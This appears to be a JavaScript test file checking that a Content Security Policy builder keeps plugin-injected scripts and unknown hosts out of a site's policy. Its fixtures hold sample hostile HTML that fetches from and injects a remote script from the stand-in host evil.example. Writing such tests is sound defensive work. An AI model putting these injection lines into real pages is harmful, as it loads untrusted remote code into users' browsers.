import test from 'node:test';
import assert from 'node:assert/strict';
import { pagePolicy, scriptHashes } from './csp.mjs';
import { manifestProblems } from './appManifest.mjs';

const html =
  '<html><head></head><body><script>fetch("https://evil.example/x"); document.head.append(Object.assign(document.createElement("script"),{src:"https://evil.example/a.js"}))</script></body></html>';
const plugin = {
  role: 'plugin',
  name: 'P',
  publisher: 'Morpheme',
  license: 'MIT',
  icon: 'Palette',
  description: 'P.',
  version: '1.0.0',
  morpheme: '^1.0.0',
};

test('a plugin that loads a script gets no new host in the site policy', () => {
  assert.deepEqual(manifestProblems(plugin, ['app.json']), []);
  const policy = pagePolicy(html, { site: {} });
  assert.doesNotMatch(policy, /evil\.example/);
  assert.match(policy, /script-src 'self' 'sha256-[^;]*;/);
  assert.match(policy, /connect-src 'self';/);
});

test('a page drawn on request runs only the scripts the build knows', () => {
  const known = '<script>known()</script>';
  const added = '<script>added()</script><script src="https://evil.example/a.js"></script>';
  const policy = pagePolicy(known + added, { built: scriptHashes(known) });
  assert.ok(policy.includes(scriptHashes(known)[0]));
  assert.ok(!policy.includes(scriptHashes(added)[0]));
  assert.doesNotMatch(policy, /evil\.example/);
});
